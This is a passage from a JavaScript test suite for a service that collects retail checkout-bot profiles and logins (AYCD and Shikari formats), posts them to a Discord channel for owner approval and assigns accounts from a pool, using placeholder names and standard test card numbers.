    paymentDetails: { nameOnCard: "Kim Lee", cardType: "Visa", cardNumber: "4242424242424242", cardExpMonth: "07", cardExpYear: "2029", cardCvv: "123" },
    sameBillingAndShippingAddress: true, onlyCheckoutOnce: false, matchNameOnCardAndAddress: true };
  await test("each store's slots also go out as AYCD JSON, as AYCD exports it, made from the CSV for apps before 1.9.87", async () => {
    const files = [{ store: "Target", kind: "profiles", text: tgtCsv }, { store: "Walmart", kind: "profiles", text: wmCsv }];
    assert.equal((await slots("/submissions", frankKey, { files, name: "Beta", slots: 2, batch: "ay" + rid() })).status, 200);
    const m = webhookPosts.at(-1), [tgt, wm] = aycdOf(m);
    assert.equal(JSON.stringify(tgt), JSON.stringify([kimAycd]), "AYCD's keys in AYCD's order, the state and country written out");
    assert.equal(m.files[0].text, JSON.stringify([kimAycd], null, 2), "indented as AYCD writes it");
    assert.deepEqual([wm[0].name, wm[0].shippingAddress.name, wm[0].billingAddress.name, wm[0].paymentDetails.nameOnCard, wm[0].sameBillingAndShippingAddress],
      ["Sam Park", "Sam Park", "Kim Lee", "Kim Lee", false], "the billing name (this row's is Kim Lee) as the name on card");
  });
  await test("billing somewhere else, Canada, Mastercard and Amex, written out as AYCD does", async () => {
    const lou = ["Lou Ng", "Lou", "Ng", "lou@example.com", "5550101", "5555555555554444", "01", "2030", "321", "9 Elm St", "Apt 2", "Toronto", "ON", "M5V 2T6", "CA", "Lou", "Ng", "1 Bay St", "", "Toronto", "ON", "M5J 2N8", "CA"];
    const amy = ["Amy Ax", "Amy", "Ax", "amy@example.com", "5550102", "378282246310005", "11", "2031", "1234", "5 Oak Rd", "", "Reno", "NV", "89501", "US", "Amy", "Ax", "5 Oak Rd", "", "Reno", "NV", "89501", "US"];
    const text = slotHead + "\r\n" + [lou, amy].map((r) => r.map(cellT).join(",")).join("\r\n");
    assert.equal((await slots("/submissions", frankKey, { files: [{ store: "Target", kind: "profiles", text }], name: "Beta", slots: 2, batch: "ay" + rid() })).status, 200);
    const [[l, a]] = aycdOf(webhookPosts.at(-1));
    assert.deepEqual([l.sameBillingAndShippingAddress, l.shippingAddress.line2, l.shippingAddress.state, l.shippingAddress.country, l.billingAddress.line1, l.billingAddress.postCode],
      [false, "Apt 2", "Ontario", "Canada", "1 Bay St", "M5J 2N8"]);
    assert.deepEqual([l.paymentDetails.cardType, a.paymentDetails.cardType, a.paymentDetails.cardCvv, a.sameBillingAndShippingAddress, a.shippingAddress.state], ["MasterCard", "Amex", "1234", true, "Nevada"]);
  });
  await test("the app's own AYCD list (1.9.87+) goes out as sent, just before its store's logins", async () => {
    const mine = [{ ...kimAycd, paymentDetails: { ...kimAycd.paymentDetails, nameOnCard: "Kim Q Lee" }, onlyCheckoutOnce: true, matchNameOnCardAndAddress: false }];
    const files = [{ store: "Target", storeKey: "target", kind: "profiles", text: tgtCsv }, { store: "Target", storeKey: "target", kind: "aycd", text: JSON.stringify(mine) },
      { store: "Target", storeKey: "target", kind: "logins", text: "kim.target@example.com:pw" }];
    assert.equal((await slots("/submissions", frankKey, { files, name: "Beta", slots: 1, batch: "ay" + rid() })).status, 200);
    const m = webhookPosts.at(-1);
    assert.deepEqual(m.files.map((f) => f.name), ["frank-target-aycd.json", "frank-target-shikari.csv", "frank-target-logins.txt"]);
    assert.equal(m.files[0].text, JSON.stringify(mine, null, 2));
  });
  await test("an AYCD list has to go with its store's CSV, one profile for each row", async () => {
    const tgt = { store: "Target", storeKey: "target", kind: "profiles", text: tgtCsv }, one = JSON.stringify([kimAycd]);
    const ay = (text, extra = {}) => ({ store: "Target", storeKey: "target", kind: "aycd", text, ...extra });
    for (const files of [
      [tgt, ay("[]")], [tgt, ay(JSON.stringify([kimAycd, kimAycd]))], [tgt, ay("{}")], [tgt, ay("not json")], [tgt, ay("[1]")], [tgt, ay("[[]]")],
      [tgt, ay(one), ay(one)], [tgt, ay(one, { store: "Walmart", storeKey: "walmart" })], [tgt, ay(one, { storeKey: "" })],
      [tgt, { ...tgt }, ay(one)],
    ]) assert.equal((await slots("/submissions", frankKey, { files, name: "Beta", slots: 1, batch: "ay" + rid() })).status, 400, JSON.stringify(files.map((f) => [f.kind, f.store, f.storeKey, f.text.slice(0, 12)])));
  });
  await test("per-store files need a store, a kind, some text, and at least one profiles CSV", async () => {
    for (const files of [
      [], [{ store: "Target", kind: "logins", text: "a@b.co:p" }],
      [{ store: "", kind: "profiles", text: tgtCsv }], [{ store: "Target", kind: "other", text: tgtCsv }],
      [{ store: "Target", kind: "profiles", text: "name,email\r\nKim,kim@example.com" }], [{ store: "Target", kind: "profiles", text: tgtCsv }, { store: "Target", kind: "logins", text: " " }],
      Array.from({ length: 81 }, (_, i) => ({ store: "Target " + i, kind: "profiles", text: tgtCsv })),
    ]) assert.equal((await slots("/submissions", frankKey, { files, slots: 1 })).status, 400, JSON.stringify(files).slice(0, 80));
  });
  await test("more than 10 files go out in follow-up messages", async () => {
    const before = webhookPosts.length;
    const files = [];
    for (let i = 0; i < 12; i++) files.push({ store: "Store " + i, kind: "profiles", text: tgtCsv }, { store: "Store " + i, kind: "logins", text: `a${i}@example.com:pw` });
    const r = await slots("/submissions", frankKey, { files, name: "Beta", slots: 12, batch: "many" + rid() });
    assert.equal(r.status, 200);
    const posts = webhookPosts.slice(before);
    assert.deepEqual(posts.map((m) => m.files.length), [10, 10, 10, 6], "three files a store: its AYCD list, its Shikari CSV and its logins");
    assert.ok(posts[0].content.startsWith("📦 **12 slots** from **@frank**"), posts[0].content);
    assert.equal(posts[1].content, `-# More files for the batch from **@frank** · license …${frankKey.slice(-4)} (11–20 of 36).`);
    assert.deepEqual(posts.flatMap((m) => plain(m).map((f) => f.text)), files.filter((f) => f.kind === "logins").map((f) => f.text), "every logins file, in order");
    assert.equal(posts.flatMap((m) => aycdOf(m)).length, 12, "and every store's AYCD list");
  });
  await test("if a follow-up message fails, the app is told, and sending again posts every file", async () => {
    const files = [];
    for (let i = 0; i < 6; i++) files.push({ store: "Shop " + i, kind: "profiles", text: tgtCsv }, { store: "Shop " + i, kind: "logins", text: `b${i}@example.com:pw` });
    const batch = "part" + rid(), before = webhookPosts.length;
    webhookFail.push(0, 500);
    assert.equal((await slots("/submissions", frankKey, { files, name: "Beta", slots: 6, batch })).status, 502);
    assert.equal(webhookPosts.length, before + 1, "the first part went out");
    assert.equal((await slots("/submissions", frankKey, { files, name: "Beta", slots: 6, batch })).status, 200);
    assert.deepEqual(webhookPosts.slice(before + 1).map((m) => m.files.length), [10, 8], "sent again in full");
  });
  console.log("\nApproving batches (2026-10-06; app 1.9.91+ shows it)");
  const approveLink = (content) => (content.match(/\[Approve or decline\]\((http[^)]+\/submissions\/review\/[^)]+)\)/) || [])[1];
  const approvePost = (link, action = "approve") => fetch(link.split("?")[0], { method: "POST", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), action }) });
  const statusOf = async (key, ids) => { const r = await slots("/submissions/status?ids=" + ids.join(","), key); return r.ok ? (await r.json()).batches : r.status; };
  let apBatch, apLink, apMsg;
  await test("each batch's message ends with an Approve link, and the app hears it's pending", async () => {
    apBatch = "appr" + rid();
    const files = [{ store: "Target", kind: "profiles", text: tgtCsv }, { store: "Target", kind: "logins", text: "kim.target@example.com:pw" }, { store: "Walmart", kind: "profiles", text: wmCsv }];
    const r = await (await slots("/submissions", frankKey, { files, name: "Beta <b>", slots: 2, batch: apBatch, stores: [{ name: "Target", n: 1 }, { name: "Walmart", n: 1, seller: 1 }] })).json();
    assert.deepEqual(r, { ok: true, id: apBatch, review: "pending" });
    apMsg = webhookPosts.at(-1); apLink = approveLink(apMsg.content);
    assert.ok(apLink && apMsg.content.endsWith(`\n⏳ **Pending your approval** · [Approve or decline](${apLink})`), apMsg.content);
    assert.match(apLink, new RegExp(`^${BASE}/submissions/review/${apBatch}\\?t=[A-Za-z0-9_-]{32}$`));
    assert.deepEqual(await statusOf(frankKey, [apBatch]), { [apBatch]: { status: "pending" } });
  });
  await test("only the license that sent a batch hears about it, and asking needs a license", async () => {
    assert.equal(await statusOf(null, [apBatch]), 401);
    assert.equal(await statusOf("PVLT-NOPE-NOPE-NOPE-NOPE", [apBatch]), 401);
    assert.deepEqual(await statusOf(GH_KEY, [apBatch]), {}, "another license gets nothing");
    assert.deepEqual(await statusOf(frankKey, ["unknown" + rid(), "bad id!", apBatch, apBatch]), { [apBatch]: { status: "pending" } }, "unknown and malformed ids are left out");
    assert.deepEqual(await statusOf(frankKey, []), {});
  });
  await test("the review page needs its token, shows the batch (never its slots), and changes nothing by itself", async () => {
    assert.equal((await fetch(apLink.replace(/t=[^&]+/, "t=nope"))).status, 404);
    assert.equal((await approvePost(apLink.replace(/t=[^&]+/, "t=nope"))).status, 404);
    assert.equal((await fetch(`${BASE}/submissions/review/nope?t=x`)).status, 404);
    const html = await (await fetch(apLink)).text();
    assert.match(html, /2 slots from Beta &lt;b&gt;/); assert.match(html, /Target 1 · Walmart 1 \(1 needs an account\)/);
    assert.match(html, /Waiting for you\./); assert.match(html, /Until then their FAFO shows these slots as Pending approval, and after, as Success\./); assert.match(html, /value="approve">Approve</); assert.match(html, /value="decline-ask">Decline</);
    assert.match(html, new RegExp(`Sent by Beta &lt;b&gt; · @frank · license …${frankKey.slice(-4)}, \\d{4}-\\d\\d-\\d\\d \\d\\d:\\d\\d UTC`));
    assert.doesNotMatch(html, /4242424242424242|kim\.target|Kim Lee/, "never the slots themselves");
    assert.deepEqual(await statusOf(frankKey, [apBatch]), { [apBatch]: { status: "pending" } });
  });
  await test("approving marks its message and tells the app, once", async () => {
    const edits = webhookEdits.length, t0 = Date.now();
    const html = await (await approvePost(apLink)).text();
    assert.match(html, /Approved\. Their FAFO now shows these slots as Success\./); assert.doesNotMatch(html, /value="approve"/);
    const st = (await statusOf(frankKey, [apBatch]))[apBatch];
    assert.equal(st.status, "approved"); assert.ok(st.at >= t0 && st.at <= Date.now(), JSON.stringify(st));
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookEdits.length, edits + 1);
    const e = webhookEdits.at(-1);
    assert.equal(e.id, apMsg.id);
    assert.equal(e.content, apMsg.content.replace(/\n⏳ [^\n]*$/, `\n✅ **Approved** <t:${Math.floor(st.at / 1000)}:f>`));
    assert.equal(e.allowed_mentions.parse.length, 0);
    assert.match(await (await approvePost(apLink)).text(), /Approved \d{4}-\d\d-\d\d \d\d:\d\d UTC\. Their FAFO shows these slots as Success\./, "approving again changes nothing");
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookEdits.length, edits + 1, "and the message isn't edited again");
    assert.deepEqual((await statusOf(frankKey, [apBatch]))[apBatch], st);
  });
  await test("sending an approved batch again says it's approved", async () => {
    const again = await (await slots("/submissions", frankKey, { files: [{ store: "Target", kind: "profiles", text: tgtCsv }], name: "Beta", slots: 2, batch: apBatch })).json();
    assert.equal(again.duplicate, true); assert.equal(again.review, "approved");
  });
  await test("a license lists its own batches (for apps before 1.9.91, which kept no batch id): when, how many, whose, decided", async () => {
    const list = async (key, q = "") => { const r = await slots("/submissions/batches" + q, key); return r.ok ? await r.json() : r.status; };
    assert.equal(await list(null), 401);
    assert.equal(await list("PVLT-NOPE-NOPE-NOPE-NOPE"), 401);
    const t0 = Date.now(), d = await list(frankKey);
    assert.ok(Math.abs(d.now - t0) < 60000, "the worker's clock, to set the app's against");
    const b = d.batches.find((x) => x.id === apBatch);
    assert.ok(b, "the approved batch is listed");
    assert.equal(b.slots, 2); assert.equal(b.name, "Beta <b>"); assert.equal(b.status, "approved");
    assert.ok(b.at > 0 && b.at <= b.decided && b.decided <= t0, JSON.stringify(b));
    assert.deepEqual(Object.keys(b).sort(), ["at", "decided", "id", "name", "slots", "status"], "nothing else: never the slots");
    assert.ok(d.batches.every((x, i) => !i || d.batches[i - 1].at <= x.at), "oldest first");
    assert.ok(d.batches.every((x) => x.status !== "pending" || !("decided" in x)), "a pending batch has no decided time");
    assert.ok(!(await list(GH_KEY)).batches.some((x) => x.id === apBatch), "another license never sees it");
    assert.ok(!(await list(frankKey, `?since=${b.at + 1}`)).batches.some((x) => x.id === apBatch), "since leaves out older ones");
    assert.ok(!(await list(frankKey, `?until=${b.at - 1}`)).batches.some((x) => x.id === apBatch), "until leaves out newer ones");
    assert.ok((await list(frankKey, `?since=${b.at}&until=${b.at}`)).batches.some((x) => x.id === apBatch), "both ends included");
  });
  await test("a batch that never reached the channel has nothing to approve; sending it again posts a new link", async () => {
    const batch = "apfail" + rid(), files = [{ store: "Target", kind: "profiles", text: tgtCsv }];
    webhookFail.push(500);
    assert.equal((await slots("/submissions", frankKey, { files, name: "Beta", slots: 1, batch })).status, 502);
    assert.deepEqual(await statusOf(frankKey, [batch]), {});
    assert.equal((await slots("/submissions", frankKey, { files, name: "Beta", slots: 1, batch })).status, 200);
    assert.deepEqual(await statusOf(frankKey, [batch]), { [batch]: { status: "pending" } });
    assert.ok(approveLink(webhookPosts.at(-1).content).includes(`/submissions/review/${batch}?t=`));
  });
  await test("a batch in several messages has its Approve link on the first", async () => {
    const before = webhookPosts.length, files = [];
    for (let i = 0; i < 6; i++) files.push({ store: "Mall " + i, kind: "profiles", text: tgtCsv }, { store: "Mall " + i, kind: "logins", text: `c${i}@example.com:pw` });
    assert.equal((await slots("/submissions", frankKey, { files, name: "Beta", slots: 6, batch: "apmany" + rid() })).status, 200);
    const posts = webhookPosts.slice(before);
    assert.equal(posts.length, 2); assert.ok(approveLink(posts[0].content)); assert.ok(!approveLink(posts[1].content));
  });
  await test("declining asks first, then marks its message and tells the app; either decision is final", async () => {
    const batch = "decl" + rid(), before = webhookPosts.length;
    assert.equal((await slots("/submissions", frankKey, { files: [{ store: "Target", kind: "profiles", text: tgtCsv }], name: "Beta", slots: 1, batch, stores: [{ name: "Target", n: 1 }] })).status, 200);
    const m = webhookPosts.slice(before).find((x) => x.content.startsWith("📦")), link = approveLink(m.content);
    const ask = await (await approvePost(link, "decline-ask")).text();
    assert.match(ask, /<h2>Decline these slots\?<\/h2>/); assert.match(ask, /Their FAFO will show these slots as Declined, and they can send them again\. This can't be undone\./);
    assert.match(ask, /value="decline">Decline</); assert.match(ask, /<form method="get"><input type="hidden" name="t" value="[A-Za-z0-9_-]{32}"><button[^>]*>Keep it waiting</);
    assert.doesNotMatch(ask, /value="approve"/, "only Decline or keep it waiting");
    assert.deepEqual(await statusOf(frankKey, [batch]), { [batch]: { status: "pending" } }, "asking changes nothing");
    const edits = webhookEdits.length, t0 = Date.now();
    const html = await (await approvePost(link, "decline")).text();
    assert.match(html, /Declined\. Their FAFO now shows these slots as Declined\.<\/p>/); assert.doesNotMatch(html, /value="(approve|decline-ask)"/);
    const st = (await statusOf(frankKey, [batch]))[batch];
    assert.equal(st.status, "declined"); assert.ok(st.at >= t0 && st.at <= Date.now(), JSON.stringify(st));
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookEdits.length, edits + 1);
    assert.equal(webhookEdits.at(-1).content, m.content.replace(/\n⏳ [^\n]*$/, `\n⛔ **Declined** <t:${Math.floor(st.at / 1000)}:f>`));
    for (const action of ["approve", "decline", "decline-ask"]) assert.match(await (await approvePost(link, action)).text(), /Declined \d{4}-\d\d-\d\d \d\d:\d\d UTC\. Their FAFO shows these slots as Declined\./);
    assert.match(await (await approvePost(apLink, "decline")).text(), /Approved \d{4}-\d\d-\d\d/, "an approved batch can't be declined");
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookEdits.length, edits + 1, "nothing edited again");
    assert.deepEqual((await statusOf(frankKey, [batch, apBatch])), { [batch]: st, [apBatch]: (await statusOf(frankKey, [apBatch]))[apBatch] });
    assert.equal((await statusOf(frankKey, [apBatch]))[apBatch].status, "approved");
    const again = await (await slots("/submissions", frankKey, { files: [{ store: "Target", kind: "profiles", text: tgtCsv }], name: "Beta", slots: 1, batch })).json();
    assert.equal(again.duplicate, true); assert.equal(again.review, "declined");
  });
  await test("admin lists whether each batch is approved, with its Approve link", async () => {
    const d = await (await admin("/admin/submissions")).json();
    const s = d.submissions.find((x) => x.id === apBatch);
    assert.equal(s.review, "approved"); assert.ok(s.decided_at > 0); assert.equal(s.review_url, apLink); assert.equal(s.review_token, undefined);
    assert.ok(d.submissions.every((x) => x.review_token === undefined));
  });
  console.log("\nAssigned accounts (app 1.9.58+)");
  let ginaKey, bobKey, reviewLink;
  const newKey = async (who) => { const r = rid(); await signIn(r, who); const st = await getJson("/discord/status/" + r); assert.equal(st.status, "issued"); return st.key; };
  const offerLink = (content) => (content.match(/\((http[^)]+\/accounts\/review\/[^)]+)\)/) || [])[1];
  const offerPost = (link, action) => fetch(link.split("?")[0], { method: "POST", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), action }) });
  const pool = Array.from({ length: 13 }, (_, i) => ({ email: `pool${i + 1}@outlook.com`, password: "Test-Pw-1!" }));
  const head = tgtCsv.split("\r\n")[0];
  const slotRow = (name, email) => `${name},${name.split(" ")[0]},${name.split(" ")[1]},${email},5550100,4242424242424242,07,2029,123,"1 Main St, Apt 2",,Austin,TX,78701,US,${name.split(" ")[0]},${name.split(" ")[1]},1 Main St,,Austin,TX,78701,US`;
  const slotCsv = (rows) => [head, ...rows].join("\r\n");
  // The account each row checks out with, from its store's AYCD list (the CSV isn't posted since 2026-10-06).
  const emailsOf = (list) => list.map((x) => x.shippingAddress.email);
  const accounts = async () => (await (await admin("/admin/accounts")).json());
  // Accounts from the one list given out (store "*"): one each, however many of the profile's slots use it (those have rows
  // of their own at their stores, shown as reused).
  const listGiven = (d) => d.given.filter((a) => a.store === "*");
  await test("two licenses for these tests", async () => { ginaKey = await newKey("gina"); bobKey = await newKey("bob"); });
  await test("a batch is named after the Discord name as written, its underscore and dot kept (Discord's markdown escapes the underscore in the message)", async () => {
    const nedKey = await newKey("ned");
    assert.equal((await slots("/submissions", nedKey, { files: [{ store: "Target", storeKey: "target", kind: "profiles", text: tgtCsv }], name: "Ned", slots: 1, batch: "nd" + rid() })).status, 200);
    assert.deepEqual(webhookPosts.at(-1).files.map((f) => f.name), ["ned.sample_x-target-aycd.json", "ned.sample_x-target-shikari.csv"]);
    assert.ok(webhookPosts.at(-1).content.startsWith(`📦 **1 slot** from **@ned.sample\\_x** · license …${nedKey.slice(-4)}\n`), webhookPosts.at(-1).content);
    // And the slot limit names it, for Submit's window (page 1.9.170); a key made by hand has none.
    assert.equal((await (await slots("/slots/limit", nedKey)).json()).discord, "ned.sample_x");
    assert.equal((await (await slots("/slots/limit", GH_KEY)).json()).discord, null);
  });
  await test("sending accounts needs a license, a store and email:password pairs", async () => {
    assert.equal((await slots("/accounts/offer", null, { store: "target", accounts: pool })).status, 401);
    for (const body of [{ store: "", accounts: pool }, { store: "Target!", accounts: pool }, { store: "target", accounts: [] }, { store: "target" },
      { store: "target", accounts: [{ email: "nope", password: "x" }] }, { store: "target", accounts: [{ email: "a@b.co", password: "" }] },
      { store: "target", accounts: [{ email: "a@b.co", password: "line\nbreak" }] }])
      assert.equal((await slots("/accounts/offer", ginaKey, body)).status, 400, JSON.stringify(body).slice(0, 70));
  });
  await test("sent accounts wait for the owner: the channel gets the count and a review link, never the accounts", async () => {
    const before = webhookPosts.length;
    const r = await (await slots("/accounts/offer", ginaKey, { store: "target", storeName: "Target", name: "Owner", accounts: [...pool, { ...pool[0], email: "POOL1@outlook.com" }] })).json();
    assert.deepEqual(r, { status: "pending", count: 13 }, "a repeated email counts once");
    await new Promise((ok) => setTimeout(ok, 400));
    assert.equal(webhookPosts.length, before + 1);
    const m = webhookPosts.at(-1).content;
    assert.match(m, /Add 13 accounts to your list for Use Assigned Account\?/, "for Target: on the one list, so no store named"); assert.match(m, /Sent by \*\*Owner\*\* · @gina/);
    assert.doesNotMatch(m, /pool1@|Test-Pw-1/, "no emails or passwords in the channel");
    reviewLink = offerLink(m); assert.ok(reviewLink, m);
    const html = await (await fetch(reviewLink)).text();
    assert.match(html, /pool1@outlook\.com/); assert.doesNotMatch(html, /Test-Pw-1/, "the review page shows emails, never passwords");
    assert.equal((await fetch(reviewLink.replace(/t=[^&]+/, "t=wrong"))).status, 404);
  });
  await test("until the owner adds them, those slots wait for an account, and the AYCD profile goes as sent", async () => {
    const files = [{ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv([slotRow("Ann One", "ann@example.com")]), assigned: 1 }];
    const r = await (await slots("/submissions", ginaKey, { files, name: "Gina", slots: 1, batch: "asg0" + rid(), stores: [{ name: "Target", n: 1, seller: 1 }] })).json();
    assert.deepEqual(r.accounts, { Target: { asked: 1, got: 0 } });
    const m = webhookPosts.at(-1);
    assert.match(m.content, /\nTarget 1 \(1 needs an account: your list has none\)\n/, "and why"); assert.match(m.content, /Profiles that need an account come last\.\n⏳ /);
    assert.deepEqual(plain(m), [], "no logins file"); assert.deepEqual(emailsOf(aycdOf(m)[0]), ["ann@example.com"], "the email as sent");
  });
  await test("adding them from the review link puts them on the list", async () => {
    assert.match(await (await offerPost(reviewLink, "add")).text(), /Added 13 to your list\./);
    await new Promise((ok) => setTimeout(ok, 300));
    const d = await accounts();
    assert.deepEqual(d.stores, [{ store: "*", total: 13, free: 13, sent: 0 }], "on the one list"); assert.equal(d.limit, 10);
    assert.match(webhookEdits.at(-1).content, /Added 13 accounts to your list/);
    assert.match(await (await offerPost(reviewLink, "refuse")).text(), /Added 13 to your list/, "decided: stays added");
    assert.equal(d.offers[0].status, "added"); assert.equal(d.offers[0].accounts, undefined, "the offer no longer holds them");
  });
  let first = [];
  await test("each slot on Use Assigned Account gets its own account: email in its row, email:password in the logins, same order", async () => {
    const files = [
      { store: "Target", storeKey: "target", kind: "profiles", text: slotCsv([slotRow("Kim Lee", "kim@example.com"), slotRow("Ann One", "ann@example.com"), slotRow("Bo Two", "bo@example.com"), slotRow("Cy Three", "cy@example.com")]), assigned: 2 },
      { store: "Target", kind: "logins", text: "kim.target@example.com:pa:ss" },
      { store: "Walmart", storeKey: "walmart", kind: "profiles", text: slotCsv([slotRow("Dee Four", "dee@example.com")]), assigned: 1 }];
    // Target's AYCD list from the app (1.9.87+); Walmart's is made from its CSV.
    const pl = (n, email) => ({ name: n, email, phone: "5550100" });
    files.splice(1, 0, { store: "Target", storeKey: "target", kind: "aycd", text: JSON.stringify(["Kim Lee", "Ann One", "Bo Two", "Cy Three"].map((n) => {
      const e = n.split(" ")[0].toLowerCase() + "@example.com"; return { name: n, notes: "", billingAddress: pl(n, e), shippingAddress: pl(n, e) }; })) });
    const r = await (await slots("/submissions", ginaKey, { files, name: "Gina", slots: 5, batch: "asg1" + rid(),
      stores: [{ name: "Target", n: 4, seller: 2 }, { name: "Walmart", n: 1, seller: 1 }] })).json();
    assert.deepEqual(r.accounts, { Target: { asked: 2, got: 2 }, Walmart: { asked: 1, got: 0 } });
    const m = webhookPosts.at(-1);
    assert.match(m.content, /\nTarget 4 \(2 assigned accounts\) · Walmart 1 \(1 needs an account: your list has none\)\n/);
    const [logF] = plain(m), [tA, wA] = aycdOf(m), em = emailsOf(tA);
    assert.deepEqual(plain(m).map((f) => f.name), ["gina-target-logins.txt"], "Walmart has no logins file");
    assert.equal(em[0], "kim@example.com"); assert.equal(em[3], "cy@example.com", "other rows as sent");
    assert.ok(/^pool\d+@outlook\.com$/.test(em[1]) && /^pool\d+@outlook\.com$/.test(em[2]) && em[1] !== em[2], em);
    assert.equal(logF.text, `kim.target@example.com:pa:ss\r\n${em[1]}:Test-Pw-1!\r\n${em[2]}:Test-Pw-1!`);
    assert.deepEqual([emailsOf(wA), wA[0].shippingAddress.line1], [["dee@example.com"], "1 Main St, Apt 2"], "no Walmart list: as sent, quoted cells and all");
    assert.deepEqual(tA.map((x) => [x.billingAddress.email, x.shippingAddress.email]), [["kim@example.com", "kim@example.com"], [em[1], em[1]], [em[2], em[2]], ["cy@example.com", "cy@example.com"]],
      "the app's AYCD list gets the same accounts, row for row, on both addresses");
    assert.equal(wA[0].billingAddress.email, "dee@example.com", "Walmart's, made from its CSV, as sent");
    first = [em[1], em[2]];
    const d = await accounts();
    assert.deepEqual(d.stores, [{ store: "*", total: 13, free: 11, sent: 2 }]);
    assert.deepEqual(listGiven(d).map((a) => [a.email, a.key_last4, a.profile, a.store_name]).sort(), [[em[1], ginaKey.slice(-4), "Ann One", "Target"], [em[2], ginaKey.slice(-4), "Bo Two", "Target"]].sort());
    assert.deepEqual(d.given.filter((a) => a.store !== "*").map((a) => [a.store, a.email, a.profile, a.reused]).sort(), [["target", em[1], "Ann One", 1], ["target", em[2], "Bo Two", 1]].sort(),
      "and each slot a row of its own at its store");
  });
  await test("a store with no logins file gets one for its accounts", async () => {
    const files = [{ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv([slotRow("Eve Five", "eve@example.com")]), assigned: 1 }];
    const r = await (await slots("/submissions", ginaKey, { files, name: "Gina", slots: 1, batch: "asg2" + rid(), stores: [{ name: "Target", n: 1, seller: 1 }] })).json();
    assert.deepEqual(r.accounts, { Target: { asked: 1, got: 1 } });
    const m = webhookPosts.at(-1), e = emailsOf(aycdOf(m)[0])[0];
    assert.deepEqual(m.files.map((f) => f.name), ["gina-target-aycd.json", "gina-target-shikari.csv", "gina-target-logins.txt"]);
    assert.equal(csvRows(shikariOf(m)[0].text)[1][3], e, "the Shikari CSV has it in the row's email column");
    assert.equal(plain(m)[0].text, `${e}:Test-Pw-1!`); assert.ok(!first.includes(e), "never one given out before");
    assert.ok(/^pool\d+@outlook\.com$/.test(e) && aycdOf(m)[0][0].billingAddress.email === e, "the AYCD profile made from the CSV has it, on both addresses");
    assert.doesNotMatch(m.content, /need an account/);
  });
  await test("a post that fails puts its accounts back; sending again picks again", async () => {
    const files = [{ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv([slotRow("Fay Six", "fay@example.com")]), assigned: 1 }];
    const batch = "asg3" + rid(), before = (await accounts()).stores[0].free;
    webhookFail.push(500);
    assert.equal((await slots("/submissions", ginaKey, { files, name: "Gina", slots: 1, batch, stores: [{ name: "Target", n: 1, seller: 1 }] })).status, 502);
    assert.equal((await accounts()).stores[0].free, before, "back on the list");
    assert.equal((await slots("/submissions", ginaKey, { files, name: "Gina", slots: 1, batch, stores: [{ name: "Target", n: 1, seller: 1 }] })).status, 200);
    assert.equal((await accounts()).stores[0].free, before - 1);
  });
  await test("if part of a batch went out, its accounts stay with it and sending again posts the same ones", async () => {
    const files = [{ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv([slotRow("Gus Seven", "gus@example.com")]), assigned: 1 }];
    for (let i = 0; i < 5; i++) files.push({ store: "Shop " + i, kind: "profiles", text: tgtCsv }, { store: "Shop " + i, kind: "logins", text: `c${i}@example.com:pw` });
    const batch = "asg4" + rid(), before = webhookPosts.length;
    webhookFail.push(0, 500);
    assert.equal((await slots("/submissions", ginaKey, { files, name: "Gina", slots: 6, batch })).status, 502);
    const sentFirst = emailsOf(aycdOf(webhookPosts[before])[0])[0];
    assert.match(sentFirst, /^pool\d+@outlook\.com$/);
    assert.equal((await slots("/submissions", ginaKey, { files, name: "Gina", slots: 6, batch })).status, 200);
    assert.equal(emailsOf(aycdOf(webhookPosts.at(-2))[0])[0], sentFirst, "the same account");
  });
  await test("a license gets 10 accounts in all; the rest of its slots wait for the owner", async () => {
    const held = listGiven(await accounts()).filter((a) => a.key_last4 === ginaKey.slice(-4)).length;
    assert.equal(held, 5);
    const rows = Array.from({ length: 6 }, (_, i) => slotRow(`Hal H${i}`, `hal${i}@example.com`));
    const files = [{ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv(rows), assigned: 6 }];
    const r = await (await slots("/submissions", ginaKey, { files, name: "Gina", slots: 6, batch: "asg5" + rid(), stores: [{ name: "Target", n: 6, seller: 6 }] })).json();
    assert.deepEqual(r.accounts, { Target: { asked: 6, got: 5 } });
    const m = webhookPosts.at(-2), em = emailsOf(aycdOf(m)[0]);
    assert.match(webhookPosts.at(-1).content, /^⚠️ \*\*Only 3 accounts left\*\* on your list for Use Assigned Account\. Send more from FAFO/, "down to ACCOUNTS_LOW_AT (3 here): the owner is told");
    assert.match(m.content, /\nTarget 6 \(5 assigned accounts, 1 needs an account: this license is at its limit of 10\)\n/, "and why");
    assert.equal(em[5], "hal5@example.com", "the last one keeps its own email");
    assert.equal(plain(m)[0].text.split("\r\n").length, 5, "five login lines, for the first five rows");
    assert.deepEqual(plain(m)[0].text.split("\r\n").map((l) => l.split(":")[0]), em.slice(0, 5), "the logins file has the same emails, row for row");
  });
  await test("at its limit, a profile sent again with its slot switched off still gets back the account it had (app 1.9.99+)", async () => {
    const mine = listGiven(await accounts()).filter((a) => a.key_last4 === ginaKey.slice(-4)), free = (await accounts()).stores[0].free;
    assert.equal(mine.length, 10);
    const hal = mine.find((a) => a.profile === "Hal H0"), before = webhookPosts.length;
    const files = [{ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv([slotRow("Hal H0", "hal0@example.com"), slotRow("Hal H9", "hal9@example.com")]), assigned: 2 }];
    const r = await (await slots("/submissions", ginaKey, { files, name: "Gina", slots: 2, batch: "asg5b" + rid(), stores: [{ name: "Target", n: 2, seller: 2 }], active: { target: ["Hal H1"] } })).json();
    assert.deepEqual(r.accounts, { Target: { asked: 2, got: 1 } });
    const m = webhookPosts.slice(before).find((x) => x.content.startsWith("📦"));
    assert.match(m.content, /\nTarget 2 \(1 assigned account, 1 they had before, 1 needs an account: this license is at its limit of 10\)\n/);
    assert.deepEqual(emailsOf(aycdOf(m)[0]), [hal.email, "hal9@example.com"]); assert.deepEqual(plain(m)[0].text.split("\r\n").map((l) => l.split(":")[0]), [hal.email]);
    assert.equal(listGiven(await accounts()).filter((a) => a.key_last4 === ginaKey.slice(-4)).length, 10, "still 10"); assert.equal((await accounts()).stores[0].free, free);
